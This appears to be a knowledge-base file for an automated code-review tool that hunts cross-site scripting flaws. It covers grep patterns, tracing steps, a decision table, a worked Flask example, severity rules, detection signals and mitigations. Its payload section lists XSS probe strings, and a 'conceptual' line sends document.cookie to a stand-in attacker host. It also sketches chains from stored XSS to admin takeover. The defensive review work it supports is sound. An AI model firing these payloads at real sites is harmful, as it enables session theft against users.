---
name: sh-kb-xss
description: "Knowledge base for finding Cross-Site Scripting - reflected, stored, and DOM-based XSS. Use when hunting XSS or reviewing untrusted data rendered into HTML/JS/attributes/URLs without context-correct encoding, or sanitizer and framework escape-hatch misuse. CWE-79, OWASP A03:2021-Injection."
---

# Cross-Site Scripting (XSS) - Hunter Knowledge Base

Untrusted input is rendered into a page such that the browser executes it as script. Impact runs in the
victim's session/origin: session theft, action-on-behalf, credential capture, worming.

## Sub-classes
- **Reflected**: input echoed straight back in the response (needs a crafted link/request).
- **Stored**: input persisted then rendered to other users (worst - hits many victims, incl. admins). Includes
  "blind" stored XSS rendered only in back-office tools, log viewers, support consoles, exports and HTML emails.
- **DOM**: client JS writes attacker data into a dangerous DOM sink without encoding (server never sees it).

## Procedure (do these in order)

Work through every step. Write each hit into your work list as `file:line`, and close each one as
`found`, `clean` or `inconclusive` before you finish.

1. **Find the raw output sinks.** Run (Graft form: `graft grep "<same pattern>" --json`):

   ```bash
   grep -rnE "innerHTML|outerHTML|dangerouslySetInnerHTML|v-html|@html|\| *safe|mark_safe|Markup\(|html_safe|raw\(|Html\.Raw|template\.(HTML|JS|URL)|document\.write|insertAdjacentHTML|th:utext|\{!!|bypassSecurityTrust|srcdoc|render_template_string|autoescape" <source and template folders>
   ```

2. **Find links and scripts built from data.** Run:

   ```bash
   grep -rnE "(href|src|action|formaction)=[\"']?(\{\{|\{|<%=|[$]\{)|location\.(href|assign|replace)|window\.open\(|eval\(|setTimeout\([\"'\`]|new Function\(" <source and template folders>
   ```

3. **Name the value and the context of each hit.** Write the variable that is output and one context:
   `HTML body`, `quoted attribute`, `unquoted attribute`, `URL attribute` (`href`, `src`), `script
   block`, `event handler`, `CSS`. The context decides which encoder would be right.
4. **Trace the value back** to a request value, a stored value, or a DOM source (`location`,
   `document.referrer`, `window.name`, `postMessage` data, a fetched API field). One hop per assignment.
   A constant, a number or an enum: close as `clean`.
5. **Look for the encoder or sanitizer on the way** and check it fits the context from step 3:
   HTML-encoding fits `HTML body` and `quoted attribute` only; a `URL attribute` needs a scheme
   allowlist (`http`, `https`) after parsing; a `script block` needs JSON encoding with `<` escaped.
   Check that nothing joins more text to the value after the sanitizer ran.
6. **Second order (stored).** When the value is stored, find every place it is rendered:
   `grep -rn "<field name>" <template and component folders>`. Each view is its own work item: the
   owner's page, other users' pages, the admin screen, e-mails, PDF and HTML exports.
7. **Missing check on messages.** For each `addEventListener("message"`, check that the handler
   compares `event.origin` with a fixed origin before using `event.data`. No check: candidate.
8. **Siblings and variants.** Grep the same helper, component or filter, and open the sibling views of
   the same field. Log each one.
9. **Log.** One `attempts.md` block per file covered, naming the encoder or the auto-escaping that
   makes a clean one clean.

## Finding or not (decision table)

Take the first row that matches.

| What the code shows | Outcome |
|---|---|
| A request, stored or DOM-source value reaches a raw sink from step 1 with no encoder or sanitizer | `candidate`, confidence 80+ |
| The value is encoded, but for another context (HTML-encoded inside a script block, an unquoted attribute or an `href`) | `candidate`, confidence 80+; name the context |
| A link attribute takes the value with no scheme allowlist, or with a prefix test only | `candidate`, confidence 80+ (`javascript:` URL) |
| A sanitizer runs, then more user text is joined or the string is parsed again; or its configuration allows scripts (`ADD_TAGS`, unknown protocols) | `candidate`, confidence 50 to 79 |
| The only guard is a blocklist of `<script>` or a single pass of tag stripping | `candidate`, confidence 80+ |
| A stored value reaches a raw sink in a view you found, but you could not find who can write it | `candidate`, confidence under 50, or `inconclusive: writer of <field> not found` |
| Output goes through the framework's auto-escaping with no raw sink (`{{ value }}` in Jinja, Django, Blade, Razor; `{value}` in React; Angular interpolation) | `clean`; note "auto-escaped" |
| The value is a number, boolean, enum or server constant | `clean`; name the type |
| A sanitizer or encoder that fits the context is the last step before the sink (DOMPurify, `bleach.clean`, a JSON encoder for scripts) | `clean`; name it and its line |
| The response is not HTML (`application/json`, or text with `nosniff`) and no client sink renders it | `clean` |
| Only the user's own input in their own session (self-XSS) | `candidate`, confidence 50 to 79, severity low; say "self-XSS" |
| Otherwise | `inconclusive: <what you could not read>` |

## Worked example

`app/search.py`, lines 21 to 26, with `templates/search.html` line 4. Autoescaping is on and the
template has no `|safe`, so a template-only check calls it clean.

```python
21  @bp.route("/search")
22  def search():
23      q = request.args.get("q", "")
24      results = find_products(q)
25      banner = Markup("Results for <b>%s</b>" % q)
26      return render_template("search.html", banner=banner, results=results)
```

```html
 4  <p class="banner">{{ banner }}</p>
```

Step 3: value `banner`, context `HTML body`.

| Hop | Where | What happens to the value |
|---|---|---|
| 1 | app/search.py:23 | `q` read from the query string |
| 2 | app/search.py:25 | `q` formatted into the HTML text first, then the result is wrapped in `Markup` |
| 3 | app/search.py:26 | `banner` passed to the template |
| 4 | templates/search.html:4 | `{{ banner }}` is not escaped, because `Markup` values are trusted |

Decision table: a request value reaches a raw sink (`Markup(`) with no encoder: row 1, `candidate`,
confidence 80+. Reflected, needs a crafted link, no login: severity `medium`. The finding line:

```json
{"id": "SH-XSS-001", "class": "xss", "title": "Reflected XSS in GET /search: q formatted into HTML before Markup()", "severity": "medium", "cwe": ["CWE-79"], "owasp": ["A03:2021-Injection"], "file": "app/search.py", "line": 25, "source": "app/search.py:23 request.args.get(\"q\") - query parameter, no login needed", "sink": "templates/search.html:4 {{ banner }} - rendered without escaping because banner is Markup", "data_flow": [{"file": "app/search.py", "line": 23, "note": "q read from the query string"}, {"file": "app/search.py", "line": 25, "note": "q put into the HTML string with % first, then the whole string wrapped in Markup (marked safe)"}, {"file": "app/search.py", "line": 26, "note": "banner passed to the template"}, {"file": "templates/search.html", "line": 4, "note": "{{ banner }} output as is: autoescape skips Markup values; context is HTML body"}], "why_it_matters": "A crafted link makes the search page run the attacker's script in the victim's session on this origin.", "payload": "/search?q=<img src=x onerror=alert(document.domain)>", "mitigation": "Apply the format to the Markup object so the argument is escaped: Markup(\"Results for <b>%s</b>\") % q, or pass q to the template and write the markup there.", "evidence": "app/search.py:25\nbanner = Markup(\"Results for <b>%s</b>\" % q)\ntemplates/search.html:4\n<p class=\"banner\">{{ banner }}</p>\nNot checked: the Content-Security-Policy header, if any.", "confidence": 90, "status": "candidate"}
```

The safe near-twin differs by one parenthesis. `%` applied to a `Markup` object escapes its
arguments, so this is clean although the same pattern matches:

```python
25      banner = Markup("Results for <b>%s</b>") % q
```

```
## [xss] app/search.py - 2026-01-15T11:05:00Z
- technique: grep Markup( and | safe; traced banner in search()
- scope: app/search.py search (GET /search), templates/search.html
- result: clean
- notes: Markup("...") % q escapes q (the format is applied to the Markup object, app/search.py:25); template uses {{ banner }} with autoescape on; no other raw sink in the template
```

## Severity for this class

| Where the script runs | Severity |
|---|---|
| Stored, and an administrator or support screen renders it | high (say in `why_it_matters` that an admin session is exposed) |
| Stored, rendered to other logged-in users | high |
| Reflected or DOM-based, victim must open a crafted link | medium |
| The same, on a page that can perform sensitive actions with one request (no re-authentication) | high |
| Self-XSS only, or blocked by a strict Content-Security-Policy that you read | low |

Reachability (from `<plugin_root>/references/severity-rubric.md` section 1, which wins over this table): the
severities above are for a route that needs NO login, unless the row says who can reach it. When any
signed-in user is needed, `critical` becomes `high` and the other values stay. When only an admin or an
internal caller can reach it, use one band lower than the signed-in value. Open registration still
counts as signed-in. This is the hunter's first severity; the verifier sets the final one from CVSS.

## Sources
Request params/body/headers/cookies/URL fragment (`location.hash`/`search`/`pathname`), `window.name`,
`postMessage` (handlers lacking an `event.origin` check), stored values (profile, comments, filenames,
`User-Agent`/`Referer` echoed into admin log views), `document.referrer`, any DB/API/third-party value that
was attacker-influenced, uploaded files served inline (SVG, HTML, XML).

## Sinks (grep targets)
- **Server templates (raw output)**: Jinja `| safe`, `{% autoescape false %}`, `Markup(`,
  `render_template_string` with input; Django `mark_safe`, `|safe`, `format_html` with unescaped args,
  `HttpResponse(user)`; ERB `raw`/`html_safe`, Rails `link_to user_url` (allows `javascript:`); Handlebars
  `{{{ }}}`; Laravel Blade `{!! !!}`; PHP `echo $_GET[..]` without `htmlspecialchars(..., ENT_QUOTES)`;
  Go `template.HTML(`/`template.JS(`/`template.URL(`/`text/template`; Thymeleaf `th:utext`; JSP `${param.x}`
  or `<%= %>` without `c:out`; ASP.NET `Html.Raw`, `Response.Write`, Blazor `MarkupString`; Express
  `res.send(`/`res.write(` with input and an HTML content type; Svelte `{@html}`.
- **DOM (JS)**: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `srcdoc`, `eval`,
  `setTimeout(str)`, `Function(`, `element.setAttribute('href'|'src', userUrl)`, `location = userStr`,
  `a.href = userStr`, `window.open(userStr)`, jQuery `.html()`/`.append(userStr)`/`$(userStr)`,
  React `dangerouslySetInnerHTML` and `href={userUrl}` (React does not block `javascript:`), Vue `v-html` and
  `:href`, Angular `bypassSecurityTrust*` and runtime-compiled templates, markdown renderers with raw HTML
  enabled (`marked`, `markdown-it` with `html: true`) whose output is not sanitized.
- **Attribute/JS context**: input into an inline event handler, `<script>` block (JSON inlined without
  escaping `<`/`</script>`), `href="javascript:"`, `style`, unquoted attribute values.

## Payloads / PoC
- Probe: `<script>alert(1)</script>`, `"><img src=x onerror=alert(1)>`, `'-alert(1)-'` (JS string context),
  `javascript:alert(1)` (href), `<svg onload=alert(1)>`.
- DOM: `#<img src=x onerror=alert(1)>` in the fragment when `location.hash` flows to `innerHTML`.
- Note `<script>` inserted via `innerHTML` does not run; use event-handler payloads there.
- Stored PoC: submit payload via the storing endpoint; load the page that renders it as another user.
- Impact PoC (don't stop at alert): conceptually `fetch('//attacker/c?'+document.cookie)` shows session
  theft - describe the impact rather than firing it at real users.

## Variant hunting
- Grep the same raw sink or helper (`renderMarkdown`, `safeHtml`, `sanitize`) and all callers; confirm each
  caller's input is actually sanitized.
- Sibling views of the same data: list vs detail vs edit vs admin vs print/export vs email vs API-to-SPA.
- Sibling fields on the same model (name, bio, title, filename, error message, search term echoed on a 404).
- Other renderers of rich text, other places `location.*` or `postMessage` data is consumed, copy-pasted
  components, legacy pages beside the new framework, and error pages that echo the request path.

## False-positive filters
- Framework **auto-escaping** on by default (React `{value}`, Angular interpolation, Jinja/Django autoescape,
  ERB default, Razor, Blade `{{ }}`) with no raw sink -> safe. Only the raw sinks above bypass it.
- Output is HTML-encoded/sanitized (DOMPurify, `bleach.clean`, OWASP Java Encoder) **for the right context**,
  and nothing modifies the string after sanitizing (post-sanitize concatenation or re-parsing can mutate it).
- Value is a strict type (number/bool/enum) or a server-controlled constant.
- Response `Content-Type` is not HTML (JSON, plain text with `nosniff`) and is not rendered by a client sink.
- CSP that blocks inline script *reduces* impact but usually is not a full fix - still report, note CSP.
  A CSP with `unsafe-inline`, `unsafe-eval`, a JSONP/open-redirect-able allowed host, or no `base-uri` is weak.
- Self-XSS only (the victim must paste or type it into their own session) is low; say so.
- Evidence for a real finding: a path from an attacker-influenced value to a raw sink with the output
  context identified, and no context-matching encoder. Incomplete fixes that still count: blocklisting
  `<script>`, single-pass tag stripping, HTML-encoding into a JS/URL/unquoted attribute context, PHP
  `htmlspecialchars` without `ENT_QUOTES` on older versions (single quotes not encoded), sanitizer configs
  loosened with `ADD_TAGS`/`ADD_ATTR`/`ALLOW_UNKNOWN_PROTOCOLS`, scheme checks that miss case, whitespace or
  control characters (`java\tscript:`), sanitizing on write but rendering in a different context.

## CWE / OWASP
CWE-79. OWASP A03:2021-Injection. Severity: use the table in "Severity for this class" above.

## Chaining hints
Stored XSS -> steal admin session -> reach admin features -> RCE/config change; XSS + CSRF-token theft ->
full state change; XSS -> keylog credentials -> `auth` takeover; `sqli`/`file-upload` write -> stored XSS.

## Detection signals (for defenders)
- **CSP violation reports** (`report-to`/`report-uri` endpoint; document URL, blocked URI, violated
  directive): inline-script, `eval`, or unknown-origin script violations on pages that never had them.
- **Web/proxy/WAF logs** (query string, POST body, `Referer`, response status): markup characters and event
  handler or `javascript:` strings in parameters, headers (`User-Agent`, `Referer`) and form fields, including
  encoded forms; a reflected value appearing unencoded in the response when response bodies are inspected.
- **Application/DB audit data**: stored fields (comments, profile, filenames) containing HTML tags or event
  attributes; scan new rows for markup in fields that should be plain text.
- **Session and API logs** after a victim views attacker content: the same session id used from a second
  IP or user agent; an admin session performing state-changing API calls (token fetch, user or role create,
  settings change) within seconds of loading a page that renders user content, with a mismatched `Referer`/`Origin`.
- **Egress/proxy logs for user browsers**: requests to unfamiliar domains carrying cookie or token-like
  query values right after a page load (exfiltration).
- **Behavior-based ideas**: (1) alert when a privileged session's request rate or API-path set changes
  abruptly after rendering a user-content view; (2) alert on sessions whose source IP or user agent changes
  mid-session for high-privilege accounts.
- ATT&CK: T1190 Exploit Public-Facing Application; T1539 Steal Web Session Cookie; T1185 Browser Session
  Hijacking; T1059.007 Command and Scripting Interpreter: JavaScript.

## Mitigation
Context-correct output encoding (prefer framework auto-escaping; avoid raw sinks); sanitize HTML with a
vetted library when rich text is required and keep it current; avoid `innerHTML`-style DOM sinks (use
`textContent`); allowlist URL schemes for links; serve uploads from a separate origin or with
`Content-Disposition: attachment`; add a strong CSP (nonces, no `unsafe-inline`) and consider Trusted Types
as defense-in-depth; set `HttpOnly` on session cookies.
